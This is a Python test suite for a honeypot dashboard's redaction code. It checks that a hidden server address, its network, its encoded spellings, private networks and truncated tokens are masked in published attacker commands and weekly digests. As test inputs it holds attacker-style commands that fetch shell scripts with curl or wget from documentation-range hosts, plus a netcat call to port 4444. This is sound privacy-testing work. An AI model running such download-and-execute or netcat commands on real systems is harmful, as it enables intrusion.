"""The privacy gaps left after the publication-seam review (redact.py, digest.py).

  1. An address that is not the visitor's own but shares a /24 with a dashboard.hide address was cut
     to that /24, which published the hidden address's network. It becomes the hide label instead.
  2. The hide list missed the hidden address written as one decimal number, in hex, dotted hex or
     octal, and URL encoded.
  3. The rows served through Publicizer.tree (boards, offenders, notables, narrative) left every
     address inside a longer string whole.
  4. The weekly digest named a top password tried by a single host.
  5. A token cut short at the end of a command (the builders cut before the policy runs) slipped
     past the full token patterns.

Every address is from the documentation ranges and every token is built from fragments and is fake.
"""
import os
import tempfile
import time
import unittest
from unittest import mock

from uninvited import digest, honeytrap, redact
from uninvited import store as store_mod
from uninvited.core import Knock
from uninvited.redact import (Publicizer, Scrubber, guard_text, publicize_text, publicize_tree)
from uninvited.store import Store

HIDDEN = "203.0.113.45"
NEIGHBOUR = "203.0.113.9"
OTHER = "198.51.100.23"
SRC = "45.33.32.77"
HIDDEN_NET = ("203.0.113", "203[.]0[.]113", "203(.)0(.)113")


def leaks_network(text: str) -> bool:
    flat = text.replace("[.]", ".").replace("(.)", ".")
    return "203.0.113" in flat or "203.000.113" in flat


class NeighbourOfAHiddenAddress(unittest.TestCase):
    def setUp(self):
        self.hide = Scrubber([HIDDEN])

    def test_a_neighbour_becomes_the_hide_label_not_its_24(self):
        for cmd in (f"ping {NEIGHBOUR}", f"curl http://{NEIGHBOUR}/x.sh", f"wget hxxp://{NEIGHBOUR.replace('.', '[.]')}/a",
                    "nc 203.000.113.009 4444", f"echo {NEIGHBOUR} {HIDDEN} {OTHER}"):
            out = publicize_text(cmd, SRC, self.hide)
            self.assertFalse(leaks_network(out), (cmd, out))
            self.assertIn("this server", out, cmd)
        out = publicize_text(f"echo {NEIGHBOUR} {OTHER}", SRC, self.hide)
        self.assertIn(OTHER, out)                          # an ordinary address is shown in full

    def test_the_visitor_own_address_is_kept_even_inside_the_hidden_network(self):
        out = publicize_text(f"echo {NEIGHBOUR}", NEIGHBOUR, self.hide)
        self.assertIn(NEIGHBOUR, out)

    def test_the_hidden_network_written_as_a_cut_address_is_hidden(self):
        for cmd in ("ping 203.0.113.x", "scan 203.0.113.*", "range 203.0.113.0/24", "subnet 203[.]0[.]113[.]x",
                    "cut at 203.0.113.", "cut at 203.0.113", "cut at 203.0.11"):
            out = publicize_text(cmd, SRC, self.hide)
            self.assertFalse(leaks_network(out), (cmd, out))
            self.assertFalse(leaks_network(guard_text(cmd, self.hide)), cmd)

    def test_other_networks_and_versions_are_left_alone(self):
        self.assertEqual(guard_text("openssl 3.0.11 on 198.51.100.x", self.hide), "openssl 3.0.11 on 198.51.100.x")
        self.assertEqual(guard_text("203.0.1130 and 1203.0.113.x", self.hide), "203.0.1130 and 1203.0.113.x")

    def test_the_scrubber_alone_still_matches_whole_addresses(self):
        # the response middleware is a whole-address guard; the network rule lives in the policy
        self.assertEqual(self.hide.text(NEIGHBOUR), NEIGHBOUR)
        self.assertEqual(self.hide.text("203.0.113.x"), "203.0.113.x")

    def test_ipv6_neighbour(self):
        hide = Scrubber(["2001:db8:1:2::45"])
        out = publicize_text("ping6 2001:db8:1:9::7 and 2001:db8:2::7", "2001:db8:5::1", hide)
        self.assertNotIn("2001:db8:1::x", out)
        self.assertIn("this server", out)
        self.assertIn("2001:db8:2::7", out)
        self.assertFalse("2001:db8:1::x" in guard_text("seen 2001:db8:1::x", hide))


class HiddenAddressSpellings(unittest.TestCase):
    def setUp(self):
        self.hide = Scrubber([HIDDEN])

    def test_every_spelling_is_hidden(self):
        n = (203 << 24) | (113 << 8) | 45
        for written in (str(n), hex(n), hex(n).upper().replace("X", "x"), "0x" + format(n, "010x"), "0" + format(n, "o"),
                        "0xcb.0x0.0x71.0x2d", "0xCB.0.0x71.45", "0313.0.0161.055", "203.0.0x71.055",
                        "203.0.28973", "203.28973", "0xcb.0x712d",
                        "203%2E0%2E113%2E45", "203%2e0%2e113%2e45", "%32%30%33%2E%30%2E%31%31%33%2E%34%35",
                        "203%252E0%252E113%252E45", "::ffff:cb00:712d", "::FFFF:CB00:712D"):
            for cmd in (f"curl http://{written}/x", f"ping {written}", written):
                out = publicize_text(cmd, SRC, self.hide)
                self.assertIn("this server", out, (cmd, out))
                self.assertNotIn(written, out, cmd)
                self.assertFalse(leaks_network(out), (cmd, out))

    def test_numbers_that_are_not_the_address_are_left_alone(self):
        n = (203 << 24) | (113 << 8) | 45
        for s in (str(n + 1), str(n) + "7", "1" + str(n), "0x" + format(n + 1, "x"), "203.0.113.46",
                  "198%2E51%2E100%2E23", "50%25 off"):
            self.assertEqual(self.hide.text(s), s, s)

    def test_a_percent_encoded_neighbour_does_not_reveal_the_network(self):
        out = publicize_text("curl http://203%2E0%2E113%2E9/x", SRC, self.hide)
        self.assertFalse(leaks_network(out.replace("%2E", ".")), out)


class SourceAwareRows(unittest.TestCase):
    def setUp(self):
        self.pub = Publicizer(Scrubber([HIDDEN]))

    def test_offender_rows_show_every_address_but_the_hidden_network(self):
        rows = [{"ip": SRC, "label": f"seen from {SRC} probing {OTHER}", "rdns": "host.example.net",
                 "protos": ["SSH"], "hits": 4},
                {"ip": "198.51.100.200", "label": f"{NEIGHBOUR} then {OTHER}", "hits": 2}]
        out = self.pub.tree(rows)
        self.assertEqual(out[0]["ip"], SRC)
        self.assertIn(SRC, out[0]["label"])
        self.assertIn(OTHER, out[0]["label"])
        self.assertEqual(out[1]["ip"], "198.51.100.200")              # a bare address field stays whole
        self.assertFalse(leaks_network(out[1]["label"]), out[1]["label"])
        self.assertEqual([sorted(r) for r in out], [sorted(r) for r in rows])   # same shape

    def test_notables_and_narrative(self):
        notables = [{"id": "n1", "tag": "FIRST THIS WEEK", "title": f"download from {OTHER}", "meta": "SSH", "ip": SRC,
                     "count": 1}]
        narrative = {"generated": 1, "hours": 1, "lines": [f"One host, {OTHER}, carried it.", f"{SRC} again."]}
        n = self.pub.tree(notables)
        self.assertEqual(n[0]["ip"], SRC)
        self.assertIn(OTHER, n[0]["title"])
        lines = self.pub.tree(narrative)["lines"]
        self.assertIn(OTHER, lines[0])
        self.assertIn(SRC, lines[1])                                  # attacker addresses are shown in full

    def test_boards(self):
        boards = {"ip": [{"key": SRC, "label": f"{SRC}", "count": 3}],
                  "isp": [{"key": f"Example Net {OTHER}", "label": f"Example Net {OTHER}", "count": 3}],
                  "user": [{"key": OTHER, "label": OTHER, "count": 2}],
                  "pass": [{"key": NEIGHBOUR, "label": NEIGHBOUR, "count": 2}]}
        out = self.pub.boards(boards)
        self.assertEqual(out["ip"][0]["key"], SRC)
        self.assertEqual(out["ip"][0]["label"], SRC)
        self.assertEqual(out["user"][0]["key"], OTHER)
        self.assertFalse(leaks_network(repr(out)), repr(out))

    def test_indicator_urls_are_kept_as_listed(self):
        rows = [{"url": "hxxp://45[.]9[.]148[.]5/x[.]sh", "sent_by": "198.51.100.7", "sightings": 1}]
        self.assertEqual(self.pub.tree(rows)[0]["url"], "hxxp://45[.]9[.]148[.]5/x[.]sh")

    def test_the_plain_tree_default_is_unchanged(self):
        self.assertEqual(publicize_tree({"a": f"to {OTHER}"}), {"a": f"to {OTHER}"})


class CutTokens(unittest.TestCase):
    def test_a_token_cut_at_the_end_is_redacted(self):
        cases = {
            "aws key": "export K=" + "AKIA" + "QX7T" + "PL",
            "github token": "git clone https://" + "ghp" + "_" + "Ab12Cd34Ef",
            "slack token": "curl -H x " + "xox" + "b-" + "12345",
            "private key": "printf '" + "-----BEGIN OPENSSH PRIV",
            "jwt": "Bearer " + "eyJhbGciOiJIUzI1NiJ9" + "." + "eyJzdWIi",
            "telegram bot": "bot" + "5732419906" + ":" + "AAFq8Lr2",
        }
        for kind, cmd in cases.items():
            for cut in (cmd, cmd + "...", cmd + "…"):
                out = publicize_text(cut)
                self.assertIn(f"[token: {kind}, redacted]", out, (kind, cut, out))
        out = publicize_text("printf '" + "-----BEGIN")
        self.assertIn("[token: private key, redacted]", out)
        out = publicize_text("aws_secret_access_key=" + "wJalrXUtnFEMI" + "/K7MDENG")
        self.assertIn("[token: aws secret, redacted]", out)
        self.assertTrue(out.startswith("aws_secret_access_key="))

    def test_a_long_command_cut_at_300_characters(self):
        cmd = ("curl -s " + "a" * 270 + " -H " + "AKIA" + "QX7T" + "PLM2" + "ZR4W" + "N8KB")[:300]
        self.assertIn("[token: aws key, redacted]", publicize_text(cmd))
        self.assertNotIn("AKIAQX7T", publicize_text(cmd))
        glued = "x" * 400 + "AKIA" + "QX7T" + "PL"            # inside a longer word: not a token prefix
        self.assertEqual(publicize_text(glued), glued)

    def test_ordinary_endings_are_left_alone(self):
        for s in ("user AIDAN", "region ASIA", "echo ACCA", "-----", "time 12:30:45", "see ghp", "BEGIN"):
            self.assertEqual(publicize_text(s), s, s)

    def test_the_same_prefix_in_the_middle_is_not_a_cut(self):
        s = "echo " + "AKIA" + "QX7T" + " done"
        self.assertEqual(publicize_text(s), s)

    def test_a_planted_value_cut_at_the_end_is_labelled(self):
        secret = next((s, n) for s, n in honeytrap.SECRETS if isinstance(s, str) and len(s) >= 14)
        value, name = secret
        cut = "mysql -p" + value[:len(value) - 3]
        out = publicize_text(cut)
        self.assertNotIn(value[:len(value) - 3], out)
        self.assertIn(f"[planted: {name}]", out)


class DigestTopPasswords(unittest.TestCase):
    def test_a_password_needs_three_hosts(self):
        tmp = tempfile.mkdtemp()
        store = Store(os.path.join(tmp, "t.db"))
        self.addCleanup(store.close)
        now = int(time.time()) - 5
        with mock.patch.object(store_mod.honeytrap, "mark", lambda knock: None):
            for i in range(30):      # one host, many tries: the most tried pair of the week
                store.record(Knock(proto="SSH", ip="45.33.32.10", port=22, ts=now - 100 - i,
                                   username="root", password="OnlyOneHostSecret9"))
            for i, ip in enumerate(("45.33.32.11", "45.33.32.12", "45.33.32.13")):
                for j in range(3):
                    store.record(Knock(proto="SSH", ip=ip, port=22, ts=now - 200 - i * 10 - j,
                                       username="admin", password="shared123"))
            for i, ip in enumerate(("45.33.32.14", "45.33.32.15")):
                for j in range(6):
                    store.record(Knock(proto="SSH", ip=ip, port=22, ts=now - 300 - i * 10 - j,
                                       username="admin", password="twohosts"))
        d = digest.build(store, {}, now + 5)
        self.assertEqual(d["top_passwords"], ["shared123"])
        self.assertFalse(any("OnlyOneHostSecret9" in s or "twohosts" in s for s in digest.story(d)))


class VisitorInTheHiddenNetwork(unittest.TestCase):
    """Visitor addresses are shown in full; one in a hidden address's network is dropped, never labeled."""

    def test_the_pages_never_write_the_hidden_slash_24(self):
        from uninvited import keys, pages_consoles, pages_home, pages_ip, search
        hide = Scrubber(["203.0.113.45"])
        for full in (pages_home.ip_full, pages_consoles.ip_full, pages_ip.ip_full, search._full,
                     keys.shown_address):
            self.assertEqual(full("203.0.113.77", hide), "", full)          # the hidden /24: no row
            self.assertEqual(full("203.0.113.45", hide), "", full)
            self.assertEqual(full("198.51.100.7", hide), "198.51.100.7", full)
            self.assertEqual(full("192.168.1.9", hide), "", full)           # private: no row
            self.assertEqual(full("10.66.0.2", hide), "", full)
            self.assertEqual(full("198.51.100.7", None), "198.51.100.7", full)   # no hide list, the whole address


PRIV = "10.66.0.2"


class PrivateAddressesInText(unittest.TestCase):
    def setUp(self):
        redact.set_own_networks(["10.66.0.0/16"])
        self.addCleanup(redact.set_own_networks, [])

    """An address in the operator's own /16 (PRIV's) typed inside a command or a URL is never
    cut to a.b.c.x: no part of it is shown (stage80 QA: 10.66.0.x showed on many pages). Other private
    addresses are generic and the decoys' invented networks must read as printed."""

    def test_masked_text_names_no_part_of_it(self):
        for cmd in (f"cd /tmp; wget http://{PRIV}/priv.sh -O q.sh", f"curl 45.95.169.50/load.sh?ip={PRIV}",
                    "ping " + PRIV[:-1] + "9"):
            out = publicize_text(cmd, SRC)
            self.assertNotIn(PRIV[:5], out.replace("[.]", "."), (cmd, out))
            self.assertIn("a private address", out)

    def test_the_decoys_invented_network_is_left_as_printed(self):
        out = guard_text("IPv4 Address. . . : 10.20.4.30")
        self.assertIn("10.20.4.30", out)
        self.assertNotIn("a private address", publicize_text("ping 192.168.1.5", SRC))

    def test_the_networks_come_from_the_config_and_none_is_built_in(self):
        from uninvited.core import Config
        redact.set_own_networks([])
        self.assertIn("10.66.0.x", publicize_text(f"ping {PRIV}", SRC).replace("[.]", "."))   # generic until listed
        Config({"dashboard": {"own_networks": ["10.66.0.0/16", "not a network"]}})
        self.assertIn("a private address", publicize_text(f"ping {PRIV}", SRC))
        Config({"services": []})                               # a config without the setting changes nothing
        self.assertIn("a private address", publicize_text(f"ping {PRIV}", SRC))
        from uninvited import configcheck
        errors = configcheck.check({"dashboard": {"own_networks": ["10.66.0.0/16", "nope"]}})[0]
        self.assertTrue(any("own_networks" in e and "nope" in e for e in errors), errors)

    def test_unmasked_text_hides_it_too(self):
        out = guard_text(f"loader at {PRIV}:8080 and 198.51.100.7")
        self.assertNotIn("10.66.", out)
        self.assertIn("198.51.100.7", out)
        self.assertEqual(guard_text("8.8.8.8"), "8.8.8.8")

    def test_public_addresses_are_shown_in_full(self):
        self.assertEqual(publicize_text("ping 198.51.100.7", SRC), "ping 198.51.100.7")


class EmailAddresses(unittest.TestCase):
    """An email address a visitor typed, as a login name, a password or in a command, is shown as it
    was typed (stage85: nothing that identifies an intruder is hidden)."""

    def test_the_policy_shows_it(self):
        for text in ("victim.person@example.org", "someone@gmail.com", "wget x; mail bob@corp.example[.]com"):
            out = publicize_text(text, SRC)
            self.assertEqual(out, text)
            self.assertNotIn("[email]", out)

    def test_word_ok_and_the_boards_keep_it(self):
        pub = Publicizer()
        self.assertTrue(pub.word_ok("someone@gmail.com"))
        self.assertTrue(pub.word_ok("Summer2026"))
        boards = pub.boards({"user": [{"key": "victim.person@example.org", "label": "victim.person@example.org",
                                       "count": 9}, {"key": "root", "label": "root", "count": 3}],
                             "cred": [{"key": "victim.person@example.org:Summer2026", "count": 5}]})
        self.assertEqual([r["key"] for r in boards["user"]], ["victim.person@example.org", "root"])
        self.assertEqual([r["key"] for r in boards["cred"]], ["victim.person@example.org:Summer2026"])


def _store():
    tmp = tempfile.mkdtemp()
    store = Store(os.path.join(tmp, "t.db"))
    return store


PRIVATE_SENDERS = (PRIV, "10.66.0.77", "192.168.1.5", "172.20.0.3", "127.0.0.1", "100.64.1.1", "169.254.3.3")


class UnshownSendersAreNotCounted(unittest.TestCase):
    """Passwords and pairs only private or hidden-network senders typed are never counted or listed
    (wordlist, boards, emerging, the digest, credential groups)."""

    def setUp(self):
        self.store = _store()
        self.addCleanup(self.store.close)
        self.store.set_hidden(["151.101.77.45"])
        self.now = int(time.time()) - 5
        with mock.patch.object(store_mod.honeytrap, "mark", lambda knock: None):
            for i, ip in enumerate(PRIVATE_SENDERS):
                for j in range(2):
                    self.store.record(Knock(proto="SSH", ip=ip, port=22, ts=self.now - 100 - i * 5 - j,
                                            username="root", password="privpw0"))
            for j in range(5):
                self.store.record(Knock(proto="SSH", ip="151.101.77.177", port=22, ts=self.now - 300 - j,
                                        username="root", password="hiddenpw"))
            for i, ip in enumerate(("45.33.32.11", "45.33.32.12", "45.33.32.13")):
                for j in range(2):
                    self.store.record(Knock(proto="SSH", ip=ip, port=22, ts=self.now - 400 - i * 5 - j,
                                            username="root", password="shared123"))
                self.store.record(Knock(proto="SSH", ip=ip, port=22, ts=self.now - 450 - i,
                                        username="root", password="privpw0"))

    def test_the_wordlist(self):
        words = dict(self.store.wordlist(100, 1, 3))
        self.assertEqual(words.get("shared123"), 6)
        self.assertEqual(words.get("privpw0"), 3)          # the 14 private tries are not counted
        self.assertNotIn("hiddenpw", words)

    def test_the_boards(self):
        b = self.store.boards("ALL", 30)
        pw = {r["key"]: r["count"] for r in b["pass"]}
        self.assertEqual(pw.get("privpw0"), 3)
        self.assertNotIn("hiddenpw", pw)
        pairs = {r["key"]: r["count"] for r in b["cred"]}
        self.assertNotIn("root:hiddenpw", pairs)
        self.assertEqual(pairs.get("root:privpw0"), 3)
        users = {r["key"]: r["count"] for r in b["user"]}
        self.assertEqual(users.get("root"), 9)
        # a new private try is taken off at once, not after the cache runs out
        with mock.patch.object(store_mod.honeytrap, "mark", lambda knock: None):
            self.store.record(Knock(proto="SSH", ip=PRIV, port=22, ts=self.now, username="root", password="newpriv"))
        self.assertNotIn("newpriv", {r["key"] for r in self.store.boards("ALL", 30)["pass"]})

    def test_new_unshown_tries_are_added_without_a_reread(self):
        """A reread scans every knock from unshown senders (seconds on the live store, stage80 ran both
        cores); new rows are added to the held counts instead, and the counts stay exact."""
        self.store.boards("ALL", 30)
        self.store.boards("SSH", 30)
        reads = []
        real = self.store._all

        def spy(sql, params=()):
            if "FROM knocks WHERE ip IN" in sql:
                reads.append(sql)
            return real(sql, params)

        with mock.patch.object(self.store, "_all", spy), \
                mock.patch.object(store_mod.honeytrap, "mark", lambda knock: None):
            for _ in range(3):
                self.store.record(Knock(proto="SSH", ip=PRIV, port=22, ts=self.now, username="root",
                                        password="shared123"))
            b_all, b_ssh = self.store.boards("ALL", 30), self.store.boards("SSH", 30)
        self.assertEqual(reads, [])
        for b in (b_all, b_ssh):
            self.assertEqual({r["key"]: r["count"] for r in b["pass"]}.get("shared123"), 6)
            self.assertEqual({r["key"]: r["count"] for r in b["user"]}.get("root"), 9)
            self.assertEqual({r["key"]: r["count"] for r in b["cred"]}.get("root:shared123"), 6)

    def test_emerging_and_the_split(self):
        em = self.store.emerging(7)
        hosts = {r["value"]: r["hosts"] for r in em["credentials"]}
        self.assertNotIn("root:hiddenpw", hosts)
        self.assertEqual(hosts.get("root:privpw0"), 3)
        split = self.store.traffic_split()
        self.assertEqual(sum((split.get("hosts") or {}).values()), 3)

    def test_credential_groups_have_no_private_member(self):
        from uninvited import analyze
        for c in analyze.clusters(self.store, 24):
            for ip in c.get("ips") or []:
                self.assertTrue(self.store.ip_shown(ip), ip)


class HiddenAddressesLeaveTheFeedHistory(unittest.TestCase):
    """An address listed before it was hidden is never sent again, not even as one that left
    (the MISP deleted attributes, /feed/changes)."""

    def test_hide_purges_the_history(self):
        import json
        from uninvited.feeds import FeedCache, MISP_STEM
        tmp = tempfile.mkdtemp()
        store = Store(os.path.join(tmp, "t.db"))
        self.addCleanup(store.close)
        now = int(time.time())
        with mock.patch.object(store_mod.honeytrap, "mark", lambda knock: None):
            for ip in ("151.101.77.177", "151.101.77.45", "45.33.32.20"):
                for j in range(6):
                    k = Knock(proto="HTTP", ip=ip, port=80, ts=now - 600 - j)
                    k.detail = {"exploit": "Apache Path Traversal"}
                    k.lines = [("exploit", "Apache Path Traversal")]
                    store.record(k)
        cache = FeedCache(store.path, state_path=os.path.join(tmp, "feed_state.json"))
        cache.refresh()
        listed = set().union(*cache.history.members.values())
        self.assertIn("151.101.77.177", listed)            # listed before the hide list said otherwise
        cache.history.changes.append((now - 10, "attackers-7d", "151.101.77.177", "-"))
        cache.hide(["151.101.77.45"])
        cache.refresh()
        misp = next(v.body.decode() for k, v in cache.files.items() if k.startswith("misp/") and k.endswith(".json")
                    and "manifest" not in k)
        self.assertNotIn("151.101.77.", misp)
        for name in ("attackers-7d", "attackers-24h"):
            ch = cache.changes(name, now - 3600) or {}
            self.assertNotIn("151.101.77.", json.dumps(ch))
        with open(os.path.join(tmp, "feed_state.json"), encoding="utf-8") as fh:
            state = fh.read()
        self.assertNotIn("151.101.77.", state)
        self.assertTrue(MISP_STEM)


if __name__ == "__main__":
    unittest.main()
